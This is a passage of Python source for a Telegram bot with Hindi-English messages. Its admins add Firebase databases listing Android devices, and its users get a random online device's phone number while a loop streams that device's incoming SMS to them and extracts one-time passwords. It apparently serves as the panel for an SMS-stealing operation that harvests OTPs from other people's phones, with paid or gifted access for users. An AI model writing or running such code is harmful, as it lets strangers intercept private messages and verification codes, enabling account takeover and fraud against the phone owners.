    if not global_fb_list:
        await _safe_edit_callback_message(
            q,
            "⚠️ <b>No numbers available right now.</b>\n\n"
            "Admin ne abhi koi Firebase add nahi kiya.\n"
            "Thodi der baad try karo.",
            parse_mode="HTML",
            reply_markup=connect_inline_kb(),
        )
        return

    await _safe_edit_callback_message(q, "⚡ Generating from ready devices...")
    devices = dict(global_device_cache.get("devices") or {})
    sess["fb_list"] = list(global_fb_list)

    if not devices:
        try:
            await refresh_global_device_cache()
            devices = dict(global_device_cache.get("devices") or {})
        except Exception:
            pass

    if not devices:
        await _safe_edit_callback_message(
            q,
            "⚠️ <b>Abhi ready online number nahi hai.</b>\n\n"
            "Admin device snapshot background me refresh ho raha hai.",
            parse_mode="HTML",
            reply_markup=connect_inline_kb(),
        )
        return

    device_id, info = random.choice(list(devices.items()))
    if not isinstance(info, dict):
        await _safe_edit_callback_message(
            q,
            "⚠️ <b>Invalid device data.</b>\n\nPlease try again.",
            parse_mode="HTML",
            reply_markup=connect_inline_kb(),
        )
        return

    sess["devices"] = {device_id: info}
    sess["current_device"] = device_id
    sess["mode"] = "online"

    tag = info.get("fb_tag", "?")
    real_cid = info.get("real_cid", device_id)
    phone = info.get("phone") or "N/A"
    raw = info.get("raw") if isinstance(info.get("raw"), dict) else {}
    network = raw.get("network") or raw.get("operator") or "—"
    android = (
        raw.get("android") or raw.get("androidVersion") or raw.get("os") or "—"
    )
    battery = raw.get("battery") or raw.get("batteryLevel") or "—"
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"

    stop_sms_monitor(uid)

    baseline_fingerprints = set()
    try:
        baseline_pairs = await fetch_last_sms(
            info.get("fb_url", ""), real_cid, limit=50
        )
        baseline_fingerprints = {
            _msg_fingerprint(key, message) for key, message in baseline_pairs
        }
        logger.info(
            "[SMS MONITOR] baseline uid=%s device=%s count=%d",
            uid,
            device_id,
            len(baseline_fingerprints),
        )
    except Exception as exc:
        logger.warning("SMS baseline unavailable: %s", exc)

    start_sms_monitor(
        context.bot,
        uid,
        chat_id,
        device_id,
        unlimited=True,
        baseline_fingerprints=baseline_fingerprints,
        fb_url=info.get("fb_url", ""),
    )

    text_msg = (
        "🎲 <b>NUMBER GENERATED</b>\n\n"
        f"📱 Device: <code>{_esc(real_cid)}</code>\n"
        f"📞 Phone: <code>{_esc(phone)}</code>\n"
        f"🌐 Panel: <code>{_esc(tag)}</code>\n"
        "📡 Status: 🟢 ONLINE\n"
        f"📶 Network: {_esc(network)}\n"
        f"🤖 Android: {_esc(android)}\n"
        f"🔋 Battery: {_esc(battery)}\n\n"
        "✅ <b>OTP Monitor ON</b>\n"
        "Naya OTP is chat me aayega.\n"
        "Dubara GENERATE pe purana monitor band + messages delete."
    )
    await _safe_edit_callback_message(
        q,
        text_msg,
        parse_mode="HTML",
        reply_markup=device_actions_kb(device_id, "online"),
    )


# ============================================================
# ADMIN COMMAND
# ============================================================
async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid not in ADMIN_IDS:
        await update.message.reply_text("⛔ Admin only.")
        return
    _stop_admin_panel_live_task(uid)
    await update.message.reply_text(
        f"🛠 <b>{BRAND_NAME} — Admin Panel</b>\n\nSelect an action:",
        parse_mode="HTML",
        reply_markup=admin_panel_kb(),
    )


# ============================================================
# CAPTCHA INPUT
# ============================================================
async def captcha_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if "force_join_captcha" not in context.user_data:
        return
    raw = (update.message.text or "").strip()
    try:
        answer = int(re.sub(r"\D", "", raw))
    except ValueError:
        await update.message.reply_text(
            _bold_blockquote(
                "❌ 𝐖𝐑𝐎𝐍𝐆 𝐀𝐍𝐒𝐖𝐄𝐑\n\n🧮 Sirf number bhejein."
            ),
            parse_mode="HTML",
        )
        return
    if answer != context.user_data.get("force_join_captcha"):
        question, new_answer = _new_math_captcha()
        context.user_data["force_join_captcha"] = new_answer
        await update.message.reply_text(
            _bold_blockquote(f"❌ 𝐖𝐑𝐎𝐍𝐆 𝐀𝐍𝐒𝐖𝐄𝐑\n\n🧮 Try: {question} = ?"),
            parse_mode="HTML",
        )
        return
    context.user_data.pop("force_join_captcha", None)
    context.user_data["force_join_verified"] = True
    verified_access_users.add(update.effective_user.id)

    await update.message.reply_text(
        _bold_blockquote(
            "✅ 𝐒𝐄𝐂𝐔𝐑𝐈𝐓𝐘 𝐕𝐄𝐑𝐈𝐅𝐈𝐄𝐃\n\n✅ Access granted!"
        ),
        parse_mode="HTML",
    )

    if not await _require_access(update, context):
        return

    await _send_main_menu(
        context,
        update.effective_chat.id,
        update.effective_user.first_name or "User",
        update.effective_user.id,
    )


# ============================================================
# ADMIN TEXT INPUT
# ============================================================
async def admin_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list
    uid = update.effective_user.id
    action = context.user_data.get("admin_action")
    if uid not in ADMIN_IDS or not action:
        return
    text = (update.message.text or "").strip()

    if action == "gift_single":
        parts = text.split()
        if len(parts) != 2:
            await update.message.reply_text(
                "❌ Format: <code>&lt;user_id&gt; &lt;hours&gt;</code>\n"
                "Example: <code>123456789 5</code>",
                parse_mode="HTML",
                reply_markup=admin_gift_kb(),
            )
            return
        try:
            target_uid = int(parts[0].strip())
            hours = float(parts[1].strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Invalid user ID or hours. Example: <code>123456789 5</code>",
                parse_mode="HTML",
                reply_markup=admin_gift_kb(),
            )
            return
        if hours <= 0 or hours > GIFT_ACCESS_MAX_HOURS:
            await update.message.reply_text(
                f"❌ Hours 1 se {GIFT_ACCESS_MAX_HOURS} ke beech hone chahiye.",
                reply_markup=admin_gift_kb(),
            )
            return
        seconds = int(hours * 3600)
        _ensure_user_record(target_uid)
        grant_access(target_uid, seconds)
        context.user_data.pop("admin_action", None)
        remaining = format_remaining_time(target_uid)
        notified = False
        try:
            await context.bot.send_message(
                chat_id=target_uid,
                text=_bold_blockquote(
                    "🎁 𝐀𝐂𝐂𝐄𝐒𝐒 𝐆𝐈𝐅𝐓𝐄𝐃\n\n"
                    f"⏳ 𝗚𝗶𝗳𝘁𝗲𝗱 𝗧𝗶𝗺𝗲 : {hours:g} 𝗛𝗼𝘂𝗿𝘀\n"
                    f"📊 𝗡𝗲𝘄 𝗔𝗰𝗰𝗲𝘀𝘀 : {remaining}\n\n"
                    "✅ 𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁."
                ),
                parse_mode="HTML",
            )
            notified = True
        except Exception as exc:
            logger.info("gift notify failed for %s: %s", target_uid, exc)
        await update.message.reply_text(
            f"✅ <b>Access Gifted</b>\n\n"
            f"👤 User: <code>{target_uid}</code>\n"
            f"⏳ Hours: <code>{hours:g}</code>\n"
            f"📊 New Access: <code>{_esc(remaining)}</code>\n"
            f"📨 Notified: <code>{'Yes' if notified else 'No'}</code>",
            parse_mode="HTML",
            reply_markup=admin_panel_kb(),
        )
        return

    if action == "gift_all":
        try:
            hours = float(text.strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Invalid hours. Example: <code>5</code>",
                parse_mode="HTML",
                reply_markup=admin_gift_kb(),
            )
            return
        if hours <= 0 or hours > GIFT_ACCESS_MAX_HOURS:
            await update.message.reply_text(
                f"❌ Hours 1 se {GIFT_ACCESS_MAX_HOURS} ke beech hone chahiye.",
                reply_markup=admin_gift_kb(),
            )
            return
        seconds = int(hours * 3600)
        context.user_data.pop("admin_action", None)
        sent = failed = 0
        for target_uid in list(known_users):
            _ensure_user_record(target_uid)
            grant_access(target_uid, seconds)
            remaining = format_remaining_time(target_uid)
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=_bold_blockquote(
                        "🎁 𝐀𝐂𝐂𝐄𝐒𝐒 𝐆𝐈𝐅𝐓𝐄𝐃\n\n"
                        f"⏳ 𝗚𝗶𝗳𝘁𝗲𝗱 𝗧𝗶𝗺𝗲 : {hours:g} 𝗛𝗼𝘂𝗿𝘀\n"
                        f"📊 𝗡𝗲𝘄 𝗔𝗰𝗰𝗲𝘀𝘀 : {remaining}\n\n"
                        "✅ 𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁."
                    ),
                    parse_mode="HTML",
                )
                sent += 1
            except Exception as exc:
                failed += 1
                logger.info("gift-all notify failed for %s: %s", target_uid, exc)
        await update.message.reply_text(
            f"🎁 <b>Gift All Complete</b>\n\n"
            f"⏳ Hours: <code>{hours:g}</code>\n"
            f"👥 Total Users: <code>{len(known_users)}</code>\n"
            f"✅ Notified: <code>{sent}</code>\n"
            f"❌ Failed: <code>{failed}</code>",
            parse_mode="HTML",
            reply_markup=admin_panel_kb(),
        )
        return

    if action == "add_firebase":
        url = normalize_fb_url(text)
        if not url:
            await update.message.reply_text("❌ Invalid Firebase URL.")
            return
        if any(u == url for u, _ in global_fb_list):
            await update.message.reply_text(
                "⚠️ Already added.", reply_markup=admin_panel_kb()
            )
            context.user_data.pop("admin_action", None)
            return
        if len(global_fb_list) >= MAX_FIREBASES:
            await update.message.reply_text(
                f"❌ Max {MAX_FIREBASES}.", reply_markup=admin_panel_kb()
            )
            context.user_data.pop("admin_action", None)
            return
        msg = await update.message.reply_text("⏳ Validating Firebase...")
        session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT)
        )
        try:
            clients, _ = await _try_fetch_clients(session, url)
            ok = bool(clients)
        finally:
            await session.close()
        if not ok:
            await msg.edit_text(
                "❌ FIREBASE DEAD / empty.", reply_markup=admin_back_kb()
            )
            return
        new_tag = f"FB{len(global_fb_list) + 1}"
        global_fb_list.append((url, new_tag))
        _save_global_firebases()
        context.user_data.pop("admin_action", None)
        await refresh_global_device_cache()
        online = offline = 0
        try:
            online, offline = await fetch_counts_from_one(url, new_tag)
        except Exception:
            pass
        await msg.edit_text(
            f"✅ <b>Firebase Added</b>\n\n🔗 <code>{new_tag}</code>\n"
            f"🟢 Online: <code>{online}</code>\n🔴 Offline: <code>{offline}</code>\n"
            f"📊 Panels: {len(global_fb_list)}/{MAX_FIREBASES}",
            parse_mode="HTML",
            reply_markup=admin_panel_kb(),
        )
        return

    if action == "add_channel":
        username = text
        if username.startswith("https://t.me/"):
            username = (
                "@" + username.rstrip("/").rsplit("/", 1)[-1].split("?", 1)[0]
            )
        if not re.fullmatch(r"@[A-Za-z0-9_]{5,32}", username):
            await update.message.reply_text(
                "❌ Valid public channel username bhejein, example: @mychannel"
            )
            return
        if any(
            str(c.get("id")).lower() == username.lower()
            for c in REQUIRED_CHANNELS
        ):
            await update.message.reply_text(
                "⚠️ Yeh channel already added hai.",
                reply_markup=admin_panel_kb(),
            )
            context.user_data.pop("admin_action", None)
            return
        try:
            chat = await context.bot.get_chat(username)
            title = chat.title or username
        except Exception as exc:
            logger.warning("admin channel validation failed: %s", exc)
            await update.message.reply_text(
                "❌ Channel nahi mila ya bot ko access nahi hai."
            )
            return
        REQUIRED_CHANNELS.append(
            {
                "id": username,
                "label": title,
                "url": f"https://t.me/{username.lstrip('@')}",
            }
        )
        _save_required_channels()
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"✅ Force-join channel added: <b>{_esc(title)}</b>",
            parse_mode="HTML",
            reply_markup=admin_panel_kb(),
        )
        return

    if action == "broadcast":
        context.user_data.pop("admin_action", None)
        sent = failed = 0
        for target_uid in list(known_users):
            try:
                await context.bot.send_message(chat_id=target_uid, text=text)
                sent += 1
            except Exception as exc:
                failed += 1
                logger.info("broadcast failed for %s: %s", target_uid, exc)
        await update.message.reply_text(
            f"📢 Broadcast complete.\n\n✅ Sent: {sent}\n❌ Failed: {failed}",
            reply_markup=admin_panel_kb(),
        )


async def text_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if context.user_data.get("admin_action"):
        await admin_text_input(update, context)
    elif "force_join_captcha" in context.user_data:
        await captcha_input(update, context)
    else:
        pass


# ============================================================
# SMS MONITOR — ORIGINAL (UNTOUCHED)
# ============================================================
async def _delete_monitor_messages(bot, uid: int, chat_id: int, message_ids=None):
    state = sms_monitor_state.get(uid, {})
    ids = list(
        message_ids
        if message_ids is not None
        else state.get("sent_message_ids", [])
    )
    if not ids:
        return
    for message_id in ids:
        try:
            await bot.delete_message(chat_id=chat_id, message_id=message_id)
        except Exception as exc:
            logger.info("could not delete SMS %s: %s", message_id, exc)
    if message_ids is None:
        state["sent_message_ids"] = []


async def _delete_monitor_status_message(bot, uid: int, chat_id: int):
    state = sms_monitor_state.get(uid, {})
    message_id = state.get("monitor_message_id")
    if not message_id:
        return
    try:
        await bot.delete_message(chat_id=chat_id, message_id=message_id)
    except Exception as exc:
        logger.info("could not delete monitor status %s: %s", message_id, exc)
    state.pop("monitor_message_id", None)


def touch_sms_monitor(uid: int):
    state = sms_monitor_state.get(uid)
    if state:
        state["last_activity"] = time.monotonic()


def stop_sms_monitor(uid: int):
    task = sms_monitor_tasks.pop(uid, None)
    state = sms_monitor_state.get(uid)
    if state:
        bot = state.get("bot")
        chat_id = state.get("chat_id")
        if bot and chat_id:
            message_ids = list(state.get("sent_message_ids", []))
            if message_ids:
                asyncio.create_task(
                    _delete_monitor_messages(bot, uid, chat_id, message_ids)
                )
            asyncio.create_task(_delete_monitor_status_message(bot, uid, chat_id))
    if task and not task.done():
        task.cancel()
    sms_monitor_state.pop(uid, None)


def _msg_fingerprint(ts_key: str, m: dict) -> str:
    sender = _extract_msg_sender(m)
    body = _extract_msg_body(m)
    tval = ""
    if isinstance(m, dict):
        for k in (
            "time",
            "timestamp",
            "receivedTime",
            "sentTime",
            "dateTime",
            "createdAt",
        ):
            v = m.get(k)
            if v is not None and str(v).strip():
                tval = str(v).strip()
                break
    return f"{ts_key}|{sender}|{body}|{tval}"


async def _sms_monitor_loop(
    bot,
    uid: int,
    chat_id: int,
    device_id: str,
    unlimited: bool = False,
    baseline_fingerprints=None,
    fb_url: str = "",
    task_token=None,
    state: dict = None,
):
    started = time.monotonic()
    seen_fingerprints = set(baseline_fingerprints or ())
    session = aiohttp.ClientSession(
        timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT)
    )
    real_cid = device_id
    resolved_fb_url = fb_url
    stop_reason = None
    try:
        tag, real_cid = _parse_prefixed(device_id)
        if not resolved_fb_url:
            resolved_fb_url = (
                (state or {}).get("fb_url")
                or sms_monitor_state.get(uid, {}).get("fb_url")
                or _find_fb_url_by_tag(uid, tag)
            )
        if not resolved_fb_url:
            return
        url_with_query = build_fb_endpoint(
            resolved_fb_url,
            f"messages/{real_cid}",
            query='orderBy="$key"&limitToLast=50',
        )
        url_plain = build_fb_endpoint(resolved_fb_url, f"messages/{real_cid}")
        while True:
            if not unlimited and (
                time.monotonic() - started >= SMS_MONITOR_DURATION
            ):
                break
            current_state = sms_monitor_state.get(uid)
            if current_state is None or current_state is not state:
                break
            if unlimited and uid not in ADMIN_IDS:
                last_activity = current_state.get("last_activity", started)
                if (
                    time.monotonic() - last_activity
                ) >= SMS_MONITOR_IDLE_TIMEOUT:
                    stop_reason = "idle"
                    break
            if uid not in ADMIN_IDS and not has_access(uid):
                stop_reason = "revoked"
                break
            data, status, err = await fb_get_json(
                session, url_with_query, retries=0, timeout=6
            )
            if (
                status != "SUCCESS"
                or not isinstance(data, (dict, list))
                or not data
            ):
                data, status, err = await fb_get_json(
                    session, url_plain, retries=0, timeout=6
                )
            if (
                status != "SUCCESS"
                or not isinstance(data, (dict, list))
                or not data
            ):
                await asyncio.sleep(SMS_MONITOR_INTERVAL)
                continue
            pairs = _newest_with_keys(data, limit=50)
            current_fps = [
                (k, m, _msg_fingerprint(k, m)) for k, m in pairs
            ]
            new_msgs = [
                (k, m, fp)
                for k, m, fp in current_fps
                if fp not in seen_fingerprints
            ]
            new_msgs.sort(key=lambda x: str(x[0]))
            for ts_key, m, fp in new_msgs:
                sender = _extract_msg_sender(m)
                body = _extract_msg_body(m)
                if not body:
                    body = "(no message body)"
                when = _extract_msg_time(m, ts_key).replace(" | ", " • ")
                otp = _extract_otp(body)
                alert_lines = [
                    "💬 ʟɪᴠᴇ ꜱᴍꜱ ʀᴇᴄᴇɪᴠᴇᴅ!",
                    "〰️〰️〰️〰️〰️〰️〰️〰️〰️〰️",
                    "",
                    f"📱 ꜰrom: {sender}",
                    f"⏱️ ᴛime: {when}",
                    "",
                    f"{body}",
                ]
                if otp:
                    alert_lines.extend(["", f"🔑 ᴏᴛᴘ ᴅᴇᴛᴇᴄᴛᴇᴅ: `{otp}`"])
                alert_text = "\n".join(alert_lines)
                try:
                    sent_message = await bot.send_message(
                        chat_id=chat_id,
                        text=_bold_blockquote(alert_text),
                        parse_mode="HTML",
                    )
                    seen_fingerprints.add(fp)
                    state = sms_monitor_state.get(uid)
                    if state is not None and state is current_state:
                        state.setdefault("sent_message_ids", []).append(
                            sent_message.message_id
                        )
                except Exception as e:
                    logger.error(
                        "[SMS MONITOR] notify error uid=%s err=%r",
                        uid,
                        e,
                        exc_info=True,
                    )
            if len(seen_fingerprints) > 500:
                seen_fingerprints = set(fp for _, _, fp in current_fps)
            await asyncio.sleep(SMS_MONITOR_INTERVAL)

        if not unlimited:
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=(
                        "⏱️ <b>SMS Monitor Auto-Stopped</b>\n\n"
                        "✅ Time poora ho gaya.\n"
                        "▶️ Dobara GENERATE NUMBER dabao."
                    ),
                    parse_mode="HTML",
                    reply_markup=connect_inline_kb(),
                )
            except Exception as e:
                logger.error(f"auto-stop notify: {e}")
        elif stop_reason == "idle":
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote(
                        "⏱️ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗔𝗨𝗧𝗢-𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                        "⚠️ 𝟭𝟬 𝗺𝗶𝗻𝘂𝘁𝗲𝘀 𝘀𝗲 𝗸𝗼𝗶 𝗯𝘂𝘁𝘁𝗼𝗻 𝗻𝗮𝗵𝗶 𝗱𝗮𝗯𝗮𝘆𝗮\n\n"
                        "🔄 𝗔𝗰𝗰𝗲𝘀𝘀 𝗮𝗴𝗮𝗶𝗻 𝗸𝗲 𝗹𝗶𝘆𝗲 /start 𝗱𝗮𝗯𝗮𝗼 𝗮𝘂𝗿 𝗻𝗮𝘆𝗮 𝗺𝗼𝗻𝗶𝘁𝗼𝗿 𝘀𝘁𝗮𝗿𝘁 𝗸𝗮𝗿𝗼."
                    ),
                    parse_mode="HTML",
                    reply_markup=connect_inline_kb(),
                )
            except Exception as e:
                logger.error(f"idle-stop notify: {e}")
        elif stop_reason == "revoked":
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote(
                        "⛔ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                        "⚠️ 𝗬𝗼𝘂𝗿 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝗿𝗲𝘃𝗼𝗸𝗲𝗱.\n\n"
                        "🔗 𝗥𝗲𝗷𝗼𝗶𝗻 𝗮𝗹𝗹 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀 𝗮𝗻𝗱 𝘀𝗲𝗻𝗱 /start"
                    ),
                    parse_mode="HTML",
                    reply_markup=connect_inline_kb(),
                )
            except Exception as e:
                logger.error(f"revoke-stop notify: {e}")
    except asyncio.CancelledError:
        raise
    except Exception as e:
        logger.error(
            "[SMS MONITOR] crashed uid=%s err=%r", uid, e, exc_info=True
        )
    finally:
        try:
            await session.close()
        except Exception:
            pass
        current_state = sms_monitor_state.get(uid)
        if current_state is state:
            sms_monitor_state.pop(uid, None)
            sms_monitor_tasks.pop(uid, None)


def start_sms_monitor(
    bot,
    uid: int,
    chat_id: int,
    device_id: str,
    unlimited: bool = False,
    baseline_fingerprints=None,
    fb_url: str = "",
):
    stop_sms_monitor(uid)
    task_token = object()
    now = time.monotonic()
    state = {
        "device_id": device_id,
        "chat_id": chat_id,
        "sent_message_ids": [],
        "bot": bot,
        "unlimited": unlimited,
        "baseline_fingerprints": set(baseline_fingerprints or ()),
        "fb_url": fb_url,
        "task_token": task_token,
        "last_activity": now,
    }
    sms_monitor_state[uid] = state
    task = asyncio.create_task(
        _sms_monitor_loop(
            bot,
            uid,
            chat_id,
            device_id,
            unlimited=unlimited,
            baseline_fingerprints=baseline_fingerprints,
            fb_url=fb_url,
            task_token=task_token,
            state=state,
        )
    )
    sms_monitor_tasks[uid] = task
    logger.info(
        "[SMS MONITOR] started uid=%s device=%s fb_url=%s baseline_count=%d",
        uid,
        device_id,
        fb_url,
        len(baseline_fingerprints or ()),
    )


def _parse_prefixed(device_id: str):
    if "|" in device_id:
        parts = device_id.split("|", 1)
        return parts[0], parts[1]
    return "", device_id


def _find_fb_url_by_tag(uid: int, tag: str) -> Optional[str]:
    for url, t in global_fb_list:
        if t == tag:
            return url
    sess = user_sessions.get(uid)
    if sess:
        for url, t in sess.get("fb_list", []):
            if t == tag:
                return url
    return None


# ============================================================
# ADMIN CALLBACKS
# ============================================================
def _admin_only(uid: int) -> bool:
    return uid in ADMIN_IDS


async def _admin_show_firebases(q):
    text = _build_admin_fb_text()
    await q.edit_message_text(
        text,
        parse_mode="HTML",
        reply_markup=admin_firebases_kb(),
    )
    await _start_admin_panel_live_task(
        q.bot, q.from_user.id, q.message.chat_id, q.message.message_id
    )


async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list, maintenance_mode, captcha_enabled, _last_refresh_time
    q = update.callback_query
    uid = q.from_user.id
    if not _admin_only(uid):
        await q.answer("Admin only.", show_alert=True)
        return
    await q.answer()
    data = q.data

    if not (
        data == "admin_manage_fb"
        or data.startswith("admin_fb_refresh:")
        or data.startswith("admin_fb_info:")
        or data.startswith("admin_fb_delete:")
    ):
        _stop_admin_panel_live_task(uid)

    if data == "admin_gift_access":
        await q.edit_message_text(
            "🎁 <b>Gift Access</b>\n\n"
            "Kaise gift karna hai?\n\n"
            "👤 <b>Single User</b> — ek user ko hours ke hisaab se access do\n"
            "👥 <b>All Users</b> — sabhi users ko same hours do\n\n"
            "Neeche se option chuno:",
            parse_mode="HTML",
            reply_markup=admin_gift_kb(),
        )
        return

    if data == "admin_gift_single":
        context.user_data["admin_action"] = "gift_single"
        await q.edit_message_text(
            "👤 <b>Gift Single User</b>\n\n"
            "Format bhejein:\n"
            "<code>&lt;user_id&gt; &lt;hours&gt;</code>\n\n"
            "Example:\n"
            "<code>123456789 5</code>\n\n"
            "Iska matlab: user 123456789 ko 5 ghante ka access.\n\n"
            "📌 <b>Hours float bhi ho sakte hain</b> (e.g. <code>0.5</code> = 30 min)",
            parse_mode="HTML",
            reply_markup=admin_gift_kb(),
        )
        return

    if data == "admin_gift_all":
        context.user_data["admin_action"] = "gift_all"
        await q.edit_message_text(
            "👥 <b>Gift All Users</b>\n\n"
            f"Sirf hours likh kar bhejein.\n"
            f"Total users: <code>{len(known_users)}</code>\n\n"
            "Example:\n"
            "<code>5</code>\n\n"
            "Iska matlab: sabhi users ko 5 ghante ka access.\n\n"
            "📌 <b>Hours float bhi ho sakte hain</b> (e.g. <code>0.5</code> = 30 min)",
            parse_mode="HTML",
            reply_markup=admin_gift_kb(),
        )
        return

    if data == "admin_toggle_maintenance":
        maintenance_mode = not maintenance_mode
        _save_maintenance_mode()
        notice = (
            _bold_blockquote("🛠️ 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡 ⚙️")
            if maintenance_mode
            else _bold_blockquote("✅ 𝗕𝗢𝗧 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗙𝗙")
        )
        sent = failed = 0
        for target_uid in list(known_users):
            try:
                await context.bot.send_message(
                    chat_id=target_uid, text=notice, parse_mode="HTML"
                )
                sent += 1
            except Exception as exc:
                failed += 1
                logger.info(
                    "maintenance notice failed for %s: %s", target_uid, exc
                )
        await q.edit_message_text(
            f"{notice}\n\n📨 Sent: {sent}\n❌ Failed: {failed}",
            parse_mode="HTML",
            reply_markup=admin_panel_kb(),
        )
        return

    if data == "admin_toggle_captcha":
        captcha_enabled = not captcha_enabled
        _save_captcha_enabled()
        await q.edit_message_text(
            f"🔐 Captcha: {'ON' if captcha_enabled else 'OFF'}",
            reply_markup=admin_panel_kb(),
        )
        return

    if data == "admin_back":
        context.user_data.pop("admin_action", None)
        await q.edit_message_text(
            f"🛠 <b>{BRAND_NAME} — Admin Panel</b>\n\nSelect an action:",
            parse_mode="HTML",
            reply_markup=admin_panel_kb(),
        )
        return

    if data == "admin_stats":
        await q.edit_message_text(
            f"📊 <b>{BRAND_NAME} — Bot Statistics</b>\n\n"
            f"👥 Total users: <code>{len(known_users)}</code>\n"
            f"🔗 Firebases: <code>{len(global_fb_list)}</code>\n"
            f"🔗 Force-join channels: <code>{len(REQUIRED_CHANNELS)}</code>\n"
            f"💾 Active sessions: <code>{len(user_sessions)}</code>\n"
            f"📨 Active SMS monitors: <code>{len(sms_monitor_tasks)}</code>\n"
            f"🔐 Captcha: <code>{'ON' if captcha_enabled else 'OFF'}</code>",
            parse_mode="HTML",
            reply_markup=admin_back_kb(),
        )
        return

    if data == "admin_add_firebase":
        if len(global_fb_list) >= MAX_FIREBASES:
            await q.answer(
                f"Max {MAX_FIREBASES} Firebase allowed.", show_alert=True
            )
            return
        context.user_data["admin_action"] = "add_firebase"
        await q.edit_message_text(
            "➕ <b>Add Firebase</b>\n\n"
            "Firebase Realtime Database URL bhejein.\n"
            "Example: <code>https://xxx-default-rtdb.firebaseio.com</code>",
            parse_mode="HTML",
            reply_markup=admin_back_kb(),
        )
        return

    if data == "admin_manage_fb":
        await _admin_show_firebases(q)
        return

    if data.startswith("admin_fb_refresh:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            url, tag = global_fb_list[idx]
            await q.edit_message_text(
                f"⏳ Refreshing <code>{_esc(tag)}</code>...", parse_mode="HTML"
            )
            await refresh_global_device_cache()
            _last_refresh_time = time.monotonic()
            text = _build_admin_fb_text()
            await q.edit_message_text(
                text,
                parse_mode="HTML",
                reply_markup=admin_firebases_kb(),
            )
            await _start_admin_panel_live_task(
                context.bot, uid, q.message.chat_id, q.message.message_id
            )
        except Exception as e:
            logger.error("admin_fb_refresh: %s", e)
            await q.edit_message_text(
                "❌ Refresh failed.", reply_markup=admin_firebases_kb()
            )
        return

    if data.startswith("admin_fb_delete:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            removed = global_fb_list.pop(idx)
            _retag_global_firebases()
            _save_global_firebases()
            await q.edit_message_text(
                f"🗑 <b>Deleted</b>\n\nRemoved: <code>{_esc(removed[1])}</code>\n"
                f"Remaining: {len(global_fb_list)}/{MAX_FIREBASES}",
                parse_mode="HTML",
                reply_markup=admin_firebases_kb(),
            )
        except Exception as e:
            logger.error("admin_fb_delete: %s", e)
            await q.answer("Delete failed.", show_alert=True)
        return

    if data.startswith("admin_fb_info:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            url, tag = global_fb_list[idx]
            per_fb = global_device_cache.get("per_fb", {}) or {}
            counts = per_fb.get(tag) or {}
            online = int(counts.get("online", 0))
            offline = int(counts.get("offline", 0))
            await q.edit_message_text(
                f"📋 <b>{_esc(tag)}</b>\n\n"
                f"🟢 Online: <code>{online}</code>\n🔴 Offline: <code>{offline}</code>\n"
                f"📊 Total: <code>{online + offline}</code>\n"
                f"🕒 <code>{_esc(global_device_cache.get('updated_at', ''))}</code>",
                parse_mode="HTML",
                reply_markup=admin_firebases_kb(),
            )
        except Exception as e:
            logger.error("admin_fb_info: %s", e)
            await q.answer("Load failed.", show_alert=True)
        return

    if data == "admin_channels":
        if REQUIRED_CHANNELS:
            lines = ["📋 <b>Force-Join Channels</b>\n"]
            for i, channel in enumerate(REQUIRED_CHANNELS, 1):
                lines.append(
                    f"{i}. <code>{_esc(channel.get('label', channel.get('id')))}</code>"
                )
            text = "\n".join(lines)
        else:
            text = "📋 <b>Force-Join Channels</b>\n\nNo channels configured."
        await q.edit_message_text(
            text, parse_mode="HTML", reply_markup=admin_channels_kb()
        )
        return

    if data == "admin_add_channel":
        context.user_data["admin_action"] = "add_channel"
        await q.edit_message_text(
            "➕ <b>Add Force-Join Channel</b>\n\n"
            "Channel username bhejein, example: <code>@mychannel</code>\n"
            "Bot ko us channel ka administrator hona chahiye.",
            parse_mode="HTML",
            reply_markup=admin_back_kb(),
        )
        return

    if data == "admin_broadcast":
        context.user_data["admin_action"] = "broadcast"
        await q.edit_message_text(
            "📢 <b>Broadcast</b>\n\n"
            "Broadcast message bhejein. Sabhi users ko send hoga.",
            parse_mode="HTML",
            reply_markup=admin_back_kb(),
        )
        return

    if data.startswith("admin_remove_channel:"):
        try:
